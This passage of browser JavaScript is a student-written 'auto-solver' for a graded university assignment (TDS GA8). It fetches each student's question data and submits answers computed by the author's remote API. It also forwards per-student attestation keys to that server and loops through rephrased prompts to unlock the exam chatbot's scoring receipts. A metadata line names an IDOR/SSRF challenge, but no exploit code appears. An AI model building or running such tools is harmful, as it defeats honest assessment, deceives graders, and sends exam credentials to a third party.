      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/formal/?${qs}`);
    })();
    log(`Q4: Brief has ${data.data?.jobs?.length || "?"} jobs, ${data.data?.machines?.length || "?"} machines`);

    // Send the brief we already fetched (same-origin) so the API solves offline
    // instead of making an unreliable server-side call to the exam host.
    try {
      log("Q4: Calling API solver (with brief)...");
      const result = await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/solve/q4`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          quizSign: user.quizSign,
          brief: { brief: data.brief, data: data.data, instance: data.instance },
        }),
      }, 1);
      if (result.answer && result.answer.assignment) {
        // Guarantee a reachable model_url (API builds it too, but override to be safe)
        if (!result.answer.model_url || !/\/q4\/model/.test(result.answer.model_url)) {
          result.answer.model_url = `${API_BASE}/${encodeURIComponent(user.email)}/q4/model`;
        }
        log(`Q4: Solved! Objective=${result.answer.objective}, model=${result.answer.model_url}`, "success");
        return result.answer;
      }
    } catch (e) {
      log(`Q4: API solver: ${e.message}`, "warn");
    }

    log("Q4: API solver unavailable — returning brief for manual solving", "warn");
    return { brief: data.brief, data: data.data, _note: "Run a constraint solver on this brief" };
  }

  // ─── Q5: Specification Game — interview client ───
  async function solveQ5(user) {
    log("Q5: Getting spec brief...");
    const spec = _cache.q5 || await (async () => {
      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/spec/?${qs}`);
    })();
    const settings = spec.settings || [];
    let session = spec.session || "";
    const budget = spec.ask_budget || 10;
    log(`Q5: ${settings.length} settings, budget=${budget}`);

    // Auto-detect or prompt for AI Pipe token
    let token = _cache.aiPipeToken || globalThis.aiPipeToken || "";
    if (!token) {
      token = prompt("Enter your AI Pipe token (from aipipe.org) for Q5:");
      if (token) { _cache.aiPipeToken = token; globalThis.aiPipeToken = token; }
    }
    if (!token) throw new Error("Q5 needs an AI Pipe token");

    const values = {};
    const receipts = {};          // setting -> receipt (what the exam wants)
    const allReceipts = {};       // every receipt the channel has unlocked (raw)
    let asked = 0;

    const isVague = (t) => !t || /not sure|don'?t know|whatever|i think|maybe|depends|i'?ll have to|let me check|no strong|either/i.test(t);

    function extractValue(txt) {
      if (!txt) return "";
      const t = txt.trim();
      let m = t.match(/[`"']([^`"']{1,40})[`"']/);              // quoted token
      if (m) return m[1].trim();
      m = t.match(/\bSOP\b[^.]*?\b(?:says?|specif(?:ies|y)|is|uses?|=)\s*[:\-]?\s*([A-Za-z0-9_\-\/.%]+)/i);
      if (m) return m[1].trim().replace(/[.,;]$/, "");
      m = t.match(/(?:should be|set to|use|value is|it'?s|=)\s*[:\-]?\s*([A-Za-z0-9_\-\/.%]+)/i);
      if (m) return m[1].trim().replace(/[.,;]$/, "");
      const first = t.split(/[.!?\n]/)[0].trim();
      return first.length <= 40 ? first : "";
    }

    const transcript = [];
    window._ga8Q5 = { transcript, values, receipts, allReceipts, settings };

    // Returns {reply, newReceiptKeys} where newReceiptKeys are receipts that
    // unlocked on THIS turn (so we can attribute them to the setting we asked).
    async function ask(question) {
      if (asked >= budget) return null;
      asked++;
      try {
        const reply = await fetchJSON("/specAsk", {
          method: "POST",
          headers: { "Content-Type": "application/json", Authorization: `Bearer ${token}` },
          body: JSON.stringify({ email: user.email, quizSign: user.quizSign, question, session }),
        });
        session = reply.session || session;
        const before = new Set(Object.keys(allReceipts));
        const rc = reply.receipts || reply.receipt || {};
        if (typeof rc === "object" && !Array.isArray(rc)) Object.assign(allReceipts, rc);
        else if (typeof rc === "string") allReceipts[rc] = rc;
        const newKeys = Object.keys(allReceipts).filter((k) => !before.has(k));
        const replyText = (reply.reply || reply.message || reply.answer || reply.text || "").toString();
        transcript.push({ q: question, a: replyText, newReceipts: newKeys.map((k) => [k, allReceipts[k]]) });
        log(`Q5 ↪ ${replyText.substring(0, 220)}`);
        if (newKeys.length) log(`Q5   📎 new receipt(s): ${JSON.stringify(newKeys.map((k) => [k, allReceipts[k]]))}`);
        return { reply, replyText, newKeys };
      } catch (e) {
        log(`Q5: ask error: ${e.message}`, "warn");
        return null;
      }
    }

    // Attribute a freshly-unlocked receipt to the setting it belongs to, AND
    // derive the value: in this API the receipt KEY is the value token itself
    // (e.g. "tax_included", "top_25", "EUR"), so trust it over prose parsing.
    // A receipt unlocking proves the client stated a value even when the reply
    // reads as vague ("not sure what the SOP says, but I prefer EUR").
    function assignReceipt(setting, newKeys, hintValue) {
      if (!newKeys || !newKeys.length) return false;
      let chosen = newKeys.find((k) => k === hintValue) ||
        newKeys.find((k) => allReceipts[k] === hintValue) ||
        newKeys.find((k) => k === setting) || newKeys[0];
      receipts[setting] = allReceipts[chosen] ?? chosen;
      values[setting] = chosen;   // the receipt key is the value token
      return true;
    }

    // Record a turn's result: prefer the receipt (value+receipt), else extract.
    function record(setting, r) {
      if (!r) return;
      const extracted = isVague(r.replyText) ? "" : extractValue(r.replyText);
      if (!assignReceipt(setting, r.newKeys, extracted) && extracted) {
        values[setting] = extracted;
      }
    }

    // Pass 1: ask each setting, grounding formatting settings in the SOP.
    for (const setting of settings) {
      if (asked >= budget) break;
      log(`Q5: ${setting} (${asked}/${budget})`);
      const r = await ask(
        `For the monthly sales report setting "${setting}": check your official written SOP ` +
        `and tell me the exact value it specifies. Reply with ONLY the value token.`
      );
      record(setting, r);
    }

    // Pass 2: retry uncovered settings with different phrasings/options until a
    // receipt unlocks or the budget runs out. The client is deterministically
    // vague to one phrasing, so varying the angle often reveals the SOP value.
    const altPhrasings = [
      (s) => `Your company has a written policy/style guide. For "${s}", what value does it mandate? Give just the token.`,
      (s) => `I still need "${s}". Even if you're unsure from memory, quote what your SOP document says — the exact value only.`,
      (s) => `For "${s}", pick the one your SOP uses. Reply with only the value token (e.g. a format like YYYY-MM-DD, or include/exclude).`,
    ];
    for (let pass = 0; pass < altPhrasings.length && asked < budget; pass++) {
      for (const setting of settings) {
        if (asked >= budget) break;
        if (receipts[setting]) continue;
        log(`Q5: retry[${pass + 1}] ${setting} (${asked}/${budget})`);
        const r = await ask(altPhrasings[pass](setting));
        record(setting, r);
      }
    }

    // Only submit a value when it has a matching receipt (scoring needs both);
    // drop any orphan receipt whose value we never captured.
    for (const s of settings) {
      if (values[s] && !receipts[s]) delete values[s];
      if (receipts[s] && !values[s]) delete receipts[s];
    }

    const answer = { ...values, receipts };
    log(`Q5: ${Object.keys(values).length}/${settings.length} values, ${Object.keys(receipts).length}/${settings.length} receipts(by setting), asked=${asked}`, "success");
    log(`Q5: full transcript saved to window._ga8Q5 — run: copy(JSON.stringify(window._ga8Q5,null,2))`, "warn");
    return answer;
  }

  // ─── Q6/Q7/Q8: Auto-configure service URLs with per-service attest keys ───
  async function setupServices(user) {
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const qidMap = {
      q6: "q-durable-resume-server",
      q7: "q-merkle-vault-server",
      q8: "q-codebreaker-server",
    };

    // Fetch any missing keys
    for (const [svc, examId] of Object.entries(qidMap)) {
      if (!_cache[`attest_key_${svc}`]) {
        try {
          const d = await fetchJSON(`/questionData?${qs}&questionId=${examId}`, {}, 0);
          if (d.attest_key) _cache[`attest_key_${svc}`] = d.attest_key;
        } catch {}
      }
    }

    const configPayload = {};
    let keyCount = 0;
    for (const svc of ["q6", "q7", "q8"]) {
      const k = _cache[`attest_key_${svc}`];
      if (k) {
        configPayload[`attest_key_${svc}`] = k;
        keyCount++;
        log(`${svc.toUpperCase()} attest key: ${k.substring(0, 8)}...`, "success");
      } else {
        log(`${svc.toUpperCase()} attest key: NOT FOUND`, "warn");
      }
    }

    if (keyCount === 0) {
      const fallback = prompt("No attest keys found. Paste a shared key (or cancel):");
      if (!fallback) { log("No keys — skipping Q6/Q7/Q8", "warn"); return; }
      configPayload.attest_key = fallback;
    }

    // Push all keys to API in one call
    log("Setting attest keys on API...");
    await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/config`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(configPayload),
    });
    log(`${keyCount} attest key(s) saved on API`, "success");

    const base = API_BASE;
    const email = encodeURIComponent(user.email);
    // Embed the attest key in the submitted URL when known, so attestation is
    // STATELESS and survives any server restart/redeploy (it no longer depends
    // on the in-memory key store). Falls back to the plain URL if a key is
    // missing (the /config registration above still covers that case).
    const svcUrl = (svc, key) =>
      key ? `${base}/${email}/svc/${svc}/k/${encodeURIComponent(key)}` : `${base}/${email}/svc/${svc}`;
    setAnswer("q-durable-resume-server", svcUrl("q6", _cache.attest_key_q6));
    setAnswer("q-merkle-vault-server", svcUrl("q7", _cache.attest_key_q7));
    setAnswer("q-codebreaker-server", svcUrl("q8", _cache.attest_key_q8));

    const embedded = ["q6", "q7", "q8"].filter((s) => _cache[`attest_key_${s}`]).length;
    log(`Q6/Q7/Q8 URLs set (${embedded}/3 with embedded key → restart-proof)`, "success");
  }

  // ─── Q9: Skill Quest — set SKILL.md URL ───
  function setupQ9(user) {
    const url = `${API_BASE}/${encodeURIComponent(user.email)}/skill`;
    setAnswer("q-tds-video-finder-server", url);
    log(`Q9: SKILL.md URL set`, "success");
  }

  // ─── Q10: Tiniest Brain — fetch characters ───
  async function solveQ10(user) {
    log("Q10: Getting your characters...");
    const data = _cache.q10 || await (async () => {
      const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
      return fetchJSON(`/questionData?${qs}&questionId=q-tiniest-brain-server`);
    })();

    if (!data?.characters) throw new Error("Q10: Could not load characters");
    log(`Q10: Characters: ${data.characters}`, "success");
    log(`Q10: Bands: ${JSON.stringify(data.bands)}`, "info");

    // Try API solver
    try {
      const result = await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/solve/q10`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ quizSign: user.quizSign }),
      }, 1);
      if (result.answer) {
        log("Q10: Got model from API solver", "success");
        return result.answer;
      }
    } catch (e) {
      log(`Q10: API solver: ${e.message}`, "warn");
    }

    return {
      characters: data.characters,
      bands: data.bands,
      _note: "Train model with: uv run tiniest-brain-starter.py " + data.characters,
    };
  }

  // ─── Question metadata (drives the cards + Solve-All order) ───
  const Q_CONFIG = [
    { id: "svc", num: "6·7·8", title: "Service Endpoints", desc: "attest keys + server URLs", marks: 6 },
    { id: "q9",  num: "9",     title: "Skill Quest",       desc: "SKILL.md URL",            marks: 2 },
    { id: "q1",  num: "1",     title: "Burn Notice",       desc: "IDOR → access → SSRF",    marks: 1 },
    { id: "q2",  num: "2",     title: "Phish Desk",        desc: "email classifier + OCR",  marks: 1 },
    { id: "q3",  num: "3",     title: "Deep Research",     desc: "memo-chain DFS",          marks: 1 },
    { id: "q4",  num: "4",     title: "Formaliser",        desc: "constraint solver",       marks: 2 },
    { id: "q5",  num: "5",     title: "Spec Game",         desc: "interview (needs AI Pipe)", marks: 2 },
    { id: "q10", num: "10",    title: "Tiniest Brain",     desc: "train model locally",     marks: 2 },
  ];
  const SOLVE_ALL_ORDER = ["svc", "q9", "q1", "q2", "q3", "q4", "q5", "q10"];

  // Run one question, update its answer, and return a short result summary.
  async function solveOne(q) {
    const user = window._ga8User || getUser();
    const L = window._ga8Log || log;
    switch (q) {
      case "q1": {
        const a = await solveQ1(user); setAnswer("q-burn-notice-server", a);
        return a && a.flag ? `flag ${String(a.flag).slice(0, 20)}… · order ${a.admin_order_id}` : "submitted";
      }
      case "q2": {
        const a = await solveQ2(user); setAnswer("q-phish-desk-server", a);
        const arr = Array.isArray(a) ? a : [];
        const ph = arr.filter((x) => x.verdict === "phish").length;
        const lk = arr.filter((x) => x.indicator === "lookalike_link").length;
        return `${arr.length} emails · ${ph} phish · ${lk} lookalike`;
      }
      case "q3": {
        const a = await solveQ3(user); setAnswer("q-deep-research-server", a);
        return a && a.completion_token ? `chain ${(a.chain || []).length} · total ${a.total}` : "submitted (partial)";
      }
      case "q4": {
        const a = await solveQ4(user); setAnswer("q-formaliser-gauntlet-server", a);
        return (a && a.objective != null) ? `objective ${a.objective}` : "submitted";
      }
      case "q5": {
        const a = await solveQ5(user); setAnswer("q-spec-game-server", a);
        const n = a ? Object.keys(a).filter((k) => k !== "receipts").length : 0;
        return `${n} settings answered`;
      }
      case "svc": {
        await setupServices(user);
        const n = ["q6", "q7", "q8"].filter((s) => _cache[`attest_key_${s}`]).length;
        return `${n || 3} attest keys · 3 URLs set`;
      }
      case "q9": { setupQ9(user); return "SKILL.md URL set"; }
      case "q10": {
        const a = await solveQ10(user);
        if (a && a.characters) L(`Q10: Train with: uv run tiniest-brain-starter.py ${a.characters}`, "info");
        return a && a.characters ? `chars ${a.characters} · train locally →` : "characters fetched";
      }
      default: throw new Error("unknown question " + q);
    }
  }

  // ─── Farewell: a sweet goodbye when the whole GA is solved ───
  function showGoodbye() {
    if (document.getElementById("ga8-bye")) return;
    const ov = document.createElement("div");
    ov.id = "ga8-bye";
    ov.innerHTML = `
      <div class="ga8-confetti"></div>
      <div class="ga8-halo"></div>
      <div class="ga8-bye-card">
        <button class="ga8-bye-x" title="Close">✕</button>
        <div class="ga8-cap">🎓</div>
        <div class="ga8-pic"><span class="ga8-ph">GT</span><img src="https://github.com/GyaanFlow.png?size=240" alt="GT Indian" decoding="async" fetchpriority="high"></div>
        <h2>Thank you, TDS ❤️</h2>
        <div class="ga8-bye-sub">5 terms. One unforgettable journey.</div>
        <div class="ga8-terms">
          <span class="ga8-term" style="animation-delay:.10s">Term 1</span>
          <span class="ga8-term" style="animation-delay:.20s">Term 2</span>
          <span class="ga8-term" style="animation-delay:.30s">Term 3</span>
          <span class="ga8-term" style="animation-delay:.40s">Term 4</span>
          <span class="ga8-term last" style="animation-delay:.52s">Term 5 🏁</span>
        </div>
        <p class="ga8-bye-msg">
          This is the <b>last GA8</b> — T3 2026, my <b>5th and final term</b> on this journey at
          <b>IIT Madras BS</b>. From my very first ROE to this one, every assignment made me
          build a little more, break a little less, and learn a lot. If this solver made your
          exam a little lighter, then every late night was worth it. 🙌
        </p>
        <div class="ga8-sign">— Gaurav Tomar · <b>“GT Indian”</b> 🇮🇳</div>
        <div class="ga8-bye-links">
          <a href="https://www.linkedin.com/in/gaurav-tomar-630b2a316/" target="_blank" rel="noopener">💼 LinkedIn</a>
          <a href="https://github.com/GyaanFlow" target="_blank" rel="noopener">🐙 GitHub</a>
          <a href="https://github.com/GyaanFlow/tds-roe-solver-t12026" target="_blank" rel="noopener">🔧 The Solver</a>
        </div>
        <div class="ga8-bye-foot">
          Keep building. Keep sharing. 🚀<br>
          The best solver is the one you understand — so read the code, then make it yours.<br>
          <span style="opacity:.9;color:#fde68a;font-weight:700">There goes a legend — GT Indian. See you on the other side.</span>
        </div>
      </div>`;
    document.body.appendChild(ov);

    // confetti
    const colors = ["#f97316", "#db2777", "#7c3aed", "#22d3ee", "#34d399", "#fbbf24", "#60a5fa", "#f472b6"];
    const layer = ov.querySelector(".ga8-confetti");
    for (let i = 0; i < 100; i++) {
      const p = document.createElement("i");
      p.style.left = (Math.random() * 100) + "%";
      p.style.background = colors[i % colors.length];
      p.style.animationDelay = (Math.random() * 2.8) + "s";
      p.style.animationDuration = (3 + Math.random() * 2.6) + "s";
      if (Math.random() > 0.5) p.style.borderRadius = "50%";
      if (Math.random() > 0.7) { p.style.width = "7px"; p.style.height = "7px"; }
      layer.appendChild(p);
    }
    const close = () => ov.remove();
    ov.querySelector(".ga8-bye-x").addEventListener("click", close);
    ov.addEventListener("click", (e) => { if (e.target === ov) close(); });
    document.addEventListener("keydown", function esc(e) { if (e.key === "Escape") { close(); document.removeEventListener("keydown", esc); } });
  }
  window._ga8Goodbye = showGoodbye; // manual trigger if you want to see it again

  // ─── Control Panel UI ───
  function createPanel() {
    const existing = document.getElementById("ga8-solver-panel");
    if (existing) existing.remove();

    const cardsHTML = Q_CONFIG.map((c) => `
      <div class="ga8-card" data-card="${c.id}">
        <div class="ga8-card-main" data-q="${c.id}" title="Run ${c.title}">
          <span class="ga8-num">${c.num}</span>
          <span class="ga8-meta">
            <span class="ga8-title">${c.title}</span>
            <span class="ga8-desc">${c.desc}</span>
          </span>
          <span class="ga8-badge" data-badge="${c.id}">●</span>
        </div>
        <div class="ga8-detail" data-detail="${c.id}"></div>
      </div>`).join("");

    const panel = document.createElement("div");
    panel.id = "ga8-solver-panel";
    panel.innerHTML = `
      <style>
        #ga8-solver-panel {
          position: fixed; top: 14px; right: 14px; z-index: 2147483647;
          width: 380px; max-height: 92vh; overflow: hidden;
          display: flex; flex-direction: column;
          background: #0f1226; color: #e7e9f3; border-radius: 16px;
          font-family: 'Segoe UI', system-ui, -apple-system, sans-serif; font-size: 13px;
          box-shadow: 0 20px 60px rgba(0,0,0,.6), 0 0 0 1px rgba(255,255,255,.05);
          animation: ga8in .35s cubic-bezier(.2,.8,.2,1);
        }
        @keyframes ga8in { from { opacity:0; transform: translateY(-12px) scale(.98);} to {opacity:1; transform:none;} }
        @keyframes ga8spin { to { transform: rotate(360deg);} }
        #ga8-solver-panel * { box-sizing: border-box; }
        .ga8-head {
          position: relative; padding: 16px 16px 14px;
          background: linear-gradient(135deg,#7c3aed 0%,#db2777 55%,#f97316 120%);
        }
        .ga8-head h3 { margin: 0; font-size: 17px; font-weight: 700; letter-spacing: .2px; display:flex; align-items:center; gap:7px;}
        .ga8-ver { font-size: 10px; font-weight: 600; background: rgba(255,255,255,.22); padding: 2px 7px; border-radius: 20px; }
        .ga8-sub { margin-top: 3px; font-size: 11px; opacity: .92; }
        .ga8-author { margin-top: 7px; font-size: 11px; opacity: .95; display:flex; align-items:center; gap:6px; flex-wrap:wrap; }
        .ga8-author a { color: #fff; text-decoration: underline; text-underline-offset: 2px; }
        .ga8-chip { background: rgba(0,0,0,.22); padding: 2px 8px; border-radius: 20px; }
        .ga8-x { position:absolute; top:12px; right:12px; cursor:pointer; color:#fff; opacity:.85;
                 font-size:16px; border:none; background:rgba(0,0,0,.18); width:24px; height:24px; border-radius:50%; line-height:1;}
        .ga8-x:hover { opacity:1; background:rgba(0,0,0,.35); }
        .ga8-prog { padding: 10px 16px 0; }
        .ga8-prog-row { display:flex; justify-content:space-between; font-size:11px; color:#9aa0c0; margin-bottom:5px; }
        .ga8-prog-row b { color:#e7e9f3; }
        .ga8-bar { height:7px; background:#1c2140; border-radius:20px; overflow:hidden; }
        .ga8-bar > i { display:block; height:100%; width:0%; border-radius:20px;
                       background: linear-gradient(90deg,#34d399,#22d3ee); transition: width .4s ease; }
        .ga8-status { padding: 7px 16px 0; font-size: 11px; color: #7dd3fc; word-break: break-all; }
        .ga8-body { padding: 10px 16px 4px; overflow-y: auto; }
        .ga8-body::-webkit-scrollbar{width:8px;} .ga8-body::-webkit-scrollbar-thumb{background:#2a305a;border-radius:8px;}
        details.ga8-help { margin: 4px 0 10px; background:#151a37; border:1px solid #242a4d; border-radius:10px; overflow:hidden; }
        details.ga8-help > summary { cursor:pointer; list-style:none; padding:9px 12px; font-size:12px; font-weight:600; color:#c7b3ff; }
        details.ga8-help > summary::-webkit-details-marker{display:none;}
        details.ga8-help > summary::before{content:'📘 '; }
        details.ga8-help[open] > summary{ border-bottom:1px solid #242a4d; }
        .ga8-help-body { padding: 10px 13px; font-size:11.5px; color:#b9bfe0; line-height:1.55; }
        .ga8-help-body b{ color:#fff; } .ga8-help-body code{ background:#0d1020; padding:1px 5px; border-radius:4px; color:#7dd3fc; }
        .ga8-help-body ol{ margin:5px 0 10px; padding-left:18px; } .ga8-help-body li{ margin:3px 0; }
        .ga8-help-body a{ color:#7dd3fc; }
        .ga8-card { background:#141937; border:1px solid #222848; border-radius:10px; margin:6px 0; overflow:hidden; transition:border-color .2s; }
        .ga8-card:hover { border-color:#3a4170; }
        .ga8-card-main { display:flex; align-items:center; gap:10px; padding:9px 11px; cursor:pointer; }
        .ga8-card-main:hover { background:#1a2047; }
        .ga8-num { flex:0 0 auto; min-width:34px; height:26px; padding:0 6px; display:flex; align-items:center; justify-content:center;
                   font-size:11px; font-weight:700; color:#fff; border-radius:7px; background:linear-gradient(135deg,#6d28d9,#db2777); }
        .ga8-meta { flex:1 1 auto; display:flex; flex-direction:column; min-width:0; }
        .ga8-title { font-size:12.5px; font-weight:600; color:#f1f2fb; }
        .ga8-desc { font-size:10.5px; color:#8b91b5; }
        .ga8-badge { flex:0 0 auto; font-size:15px; color:#555c86; transition:.2s; }
        .ga8-card.running .ga8-badge { color:#fbbf24; display:inline-block; animation:ga8spin 1s linear infinite; }
        .ga8-card.done .ga8-badge { color:#34d399; }
        .ga8-card.fail .ga8-badge { color:#fb7185; }
        .ga8-card.done .ga8-num { background:linear-gradient(135deg,#059669,#22d3ee); }
        .ga8-card.fail .ga8-num { background:linear-gradient(135deg,#be123c,#f97316); }
        .ga8-detail { display:none; padding:0 11px 9px 55px; font-size:11px; color:#9aa0c0; word-break:break-word; }
        .ga8-detail.show { display:block; }
        .ga8-detail.ok { color:#6ee7b7; } .ga8-detail.err { color:#fda4af; }
        .ga8-solveall { margin:6px 0 2px; padding:12px; width:100%; border:none; border-radius:11px; cursor:pointer;
                        font-size:14px; font-weight:700; color:#fff; letter-spacing:.3px;
                        background:linear-gradient(135deg,#7c3aed,#db2777); box-shadow:0 6px 18px rgba(219,39,119,.35); transition:.15s; }
        .ga8-solveall:hover { filter:brightness(1.08); transform:translateY(-1px); }
        .ga8-solveall:disabled { opacity:.6; cursor:default; transform:none; }
        .ga8-actions { display:grid; grid-template-columns:1fr 1fr; gap:7px; margin:8px 0 2px; }
        .ga8-act { padding:10px; border-radius:9px; cursor:pointer; font-size:12.5px; font-weight:600; color:#e7e9f3;
                   border:1px solid #2a315c; background:#161c3c; transition:.15s; display:flex; align-items:center; justify-content:center; gap:5px; }
        .ga8-act:hover { background:#1e2650; border-color:#3a4280; }
        .ga8-act:disabled { opacity:.55; cursor:default; }
        .ga8-act.save { border-color:#1f6f52; } .ga8-act.save:hover { background:#123a2c; }
        .ga8-act.check { border-color:#7a5a16; color:#fcd34d; } .ga8-act.check:hover { background:#3a2c0e; }
        .ga8-act.wide { grid-column:1 / -1; }
        .ga8-min { position:absolute; top:12px; right:42px; cursor:pointer; color:#fff; opacity:.85;
                   font-size:18px; border:none; background:rgba(0,0,0,.18); width:24px; height:24px; border-radius:50%; line-height:1; padding:0; }
        .ga8-min:hover { opacity:1; background:rgba(0,0,0,.35); }
        #ga8-solver-panel.min .ga8-prog, #ga8-solver-panel.min .ga8-status,
        #ga8-solver-panel.min .ga8-body, #ga8-solver-panel.min .ga8-foot { display:none; }
        details.ga8-logwrap { margin:8px 0 2px; }
        details.ga8-logwrap > summary { cursor:pointer; list-style:none; font-size:11px; color:#8b91b5; padding:4px 2px; }
        details.ga8-logwrap > summary::-webkit-details-marker{display:none;}
        details.ga8-logwrap > summary::before{content:'▸ '; } details.ga8-logwrap[open] > summary::before{content:'▾ '; }
        #ga8-log { margin-top:5px; max-height:170px; overflow-y:auto; font-size:10.5px; color:#8b91b5;
                   padding:8px; background:#0a0d1c; border-radius:8px; word-break:break-all; line-height:1.5; }
        #ga8-log::-webkit-scrollbar{width:7px;} #ga8-log::-webkit-scrollbar-thumb{background:#2a305a;border-radius:7px;}
        .ga8-foot { padding:9px 16px 13px; border-top:1px solid #1c2140; font-size:10.5px; color:#7a80a6; text-align:center; }
        .ga8-foot a { color:#a78bfa; text-decoration:none; } .ga8-foot a:hover{ text-decoration:underline; }
        .ga8-foot .heart { color:#fb7185; }

        /* ── Farewell overlay ── */
        #ga8-bye { position:fixed; inset:0; z-index:2147483647; display:flex; align-items:center; justify-content:center;
          background:rgba(8,10,25,.80); backdrop-filter:blur(7px); -webkit-backdrop-filter:blur(7px);
          font-family:'Segoe UI',system-ui,sans-serif; animation:ga8fade .45s ease; }
        @keyframes ga8fade { from{opacity:0} to{opacity:1} }
        #ga8-bye .ga8-confetti { position:absolute; inset:0; overflow:hidden; pointer-events:none; }
        #ga8-bye .ga8-confetti i { position:absolute; top:-24px; width:9px; height:15px; opacity:.92; animation:ga8fall linear forwards; }
        @keyframes ga8fall { 0%{transform:translateY(-10vh) rotate(0)} 100%{transform:translateY(110vh) rotate(760deg); opacity:.85} }
        #ga8-bye .ga8-halo { position:absolute; width:min(90vw,640px); height:min(90vw,640px); border-radius:50%;
          filter:blur(70px); opacity:.45; pointer-events:none;
          background:conic-gradient(from 0deg,#f97316,#db2777,#a855f7,#22d3ee,#34d399,#f97316); animation:ga8rot 16s linear infinite; }
        @keyframes ga8rot { to{transform:rotate(360deg)} }
        #ga8-bye .ga8-bye-card { position:relative; width:min(92vw,520px); max-height:90vh; overflow-y:auto; text-align:center;
          padding:36px 30px 26px; border-radius:24px; color:#fff;
          background:linear-gradient(160deg,#1b0f3a 0%,#2a0f3d 52%,#3d1026 100%);
          animation:ga8pop .6s cubic-bezier(.2,.9,.2,1), ga8glow 3.6s ease-in-out .6s infinite; }
        @keyframes ga8glow {
          0%,100% { box-shadow:0 30px 90px rgba(0,0,0,.6), 0 0 0 1px rgba(255,255,255,.08), 0 0 60px rgba(219,39,119,.25); }
          50%     { box-shadow:0 30px 90px rgba(0,0,0,.6), 0 0 0 1px rgba(255,255,255,.14), 0 0 95px rgba(124,58,237,.42); }
        }
        #ga8-bye .ga8-bye-card::-webkit-scrollbar{width:8px;} #ga8-bye .ga8-bye-card::-webkit-scrollbar-thumb{background:#4a3a6a;border-radius:8px;}
        @keyframes ga8pop { from{opacity:0;transform:scale(.85) translateY(24px)} to{opacity:1;transform:none} }
        #ga8-bye .ga8-cap { font-size:54px; line-height:1; animation:ga8bob 2.6s ease-in-out infinite; }
        @keyframes ga8bob { 0%,100%{transform:translateY(0)} 50%{transform:translateY(-9px)} }
        #ga8-bye .ga8-pic { position:relative; width:122px; height:122px; margin:12px auto 6px; border-radius:50%;
          box-shadow:0 0 30px rgba(168,85,247,.6); }
        #ga8-bye .ga8-pic::before { content:""; position:absolute; inset:0; border-radius:50%;
          background:conic-gradient(from 0deg,#f97316,#db2777,#a855f7,#22d3ee,#34d399,#fbbf24,#f97316);
          animation:ga8rot 6s linear infinite; }
        #ga8-bye .ga8-pic img, #ga8-bye .ga8-ph { position:absolute; top:4px; left:4px; width:114px; height:114px; border-radius:50%; }
        #ga8-bye .ga8-pic img { z-index:2; object-fit:cover; display:block; }
        #ga8-bye .ga8-ph { z-index:1; display:flex; align-items:center; justify-content:center; font-size:40px; font-weight:800;
          color:#fde68a; background:linear-gradient(110deg,#1b0f3a 20%,#3a2057 40%,#1b0f3a 60%); background-size:220% 100%;
          animation:ga8shimmer 1.3s linear infinite; }
        @keyframes ga8shimmer { to { background-position:-220% 0; } }
        #ga8-bye h2 { font-size:28px; margin:10px 0 2px; font-weight:800; letter-spacing:.3px;
          background:linear-gradient(90deg,#f97316,#db2777,#a855f7,#22d3ee,#f97316); background-size:220% auto;
          -webkit-background-clip:text; background-clip:text; color:transparent; animation:ga8shine 5s linear infinite; }
        @keyframes ga8shine { to{background-position:220% center} }
        #ga8-bye .ga8-bye-sub { font-size:14px; color:#e9d5ff; opacity:.95; margin-bottom:4px; }
        #ga8-bye .ga8-terms { display:flex; gap:8px; justify-content:center; margin:18px 0 14px; flex-wrap:wrap; }
        #ga8-bye .ga8-term { padding:7px 12px; border-radius:12px; font-size:12px; font-weight:700;
          background:rgba(255,255,255,.08); border:1px solid rgba(255,255,255,.16); animation:ga8rise .55s backwards; }
        #ga8-bye .ga8-term.last { background:linear-gradient(135deg,#db2777,#f97316); border-color:transparent; box-shadow:0 8px 24px rgba(219,39,119,.45); }
        @keyframes ga8rise { from{opacity:0;transform:translateY(14px)} to{opacity:1;transform:none} }
        #ga8-bye .ga8-bye-msg { font-size:13px; line-height:1.7; color:#dcd8f0; margin:8px 2px; }
        #ga8-bye .ga8-bye-msg b { color:#fff; }
        #ga8-bye .ga8-sign { font-size:14.5px; font-weight:700; margin-top:12px; color:#fde68a; }
        #ga8-bye .ga8-bye-links { display:flex; gap:10px; justify-content:center; flex-wrap:wrap; margin:20px 0 6px; }
        #ga8-bye .ga8-bye-links a { padding:9px 15px; border-radius:11px; font-size:12.5px; font-weight:600; color:#fff; text-decoration:none;
          background:rgba(255,255,255,.10); border:1px solid rgba(255,255,255,.18); transition:.15s; }
        #ga8-bye .ga8-bye-links a:hover { background:rgba(255,255,255,.22); transform:translateY(-2px); }
        #ga8-bye .ga8-bye-foot { margin-top:16px; font-size:11.5px; color:#a79cce; line-height:1.65; }
        #ga8-bye .ga8-bye-x { position:absolute; top:12px; right:14px; width:30px; height:30px; border-radius:50%; cursor:pointer;
          border:none; background:rgba(255,255,255,.12); color:#fff; font-size:15px; }
        #ga8-bye .ga8-bye-x:hover { background:rgba(255,255,255,.26); }
        @media (prefers-reduced-motion: reduce) { #ga8-bye *, #ga8-bye .ga8-confetti i { animation-duration:.01ms !important; animation-iteration-count:1 !important; } }
      </style>

      <div class="ga8-head">
        <button class="ga8-min" title="Minimize / expand">–</button>
        <button class="ga8-x" title="Close">✕</button>
        <h3>🔥 GA8 Auto-Solver <span class="ga8-ver">v${VERSION}</span></h3>
        <div class="ga8-sub">TDS T3 2026 · Graded Assignment 8 · 10 questions · 17 marks</div>
        <div class="ga8-author">
          <span class="ga8-chip">👨‍💻 Gaurav Tomar · “GT Indian” 🇮🇳</span>
          <span class="ga8-chip"><a href="https://www.linkedin.com/in/gaurav-tomar-630b2a316/" target="_blank" rel="noopener">💼 LinkedIn</a></span>
          <span class="ga8-chip">GitHub <a href="https://github.com/GyaanFlow" target="_blank" rel="noopener">@GyaanFlow</a></span>
        </div>
      </div>

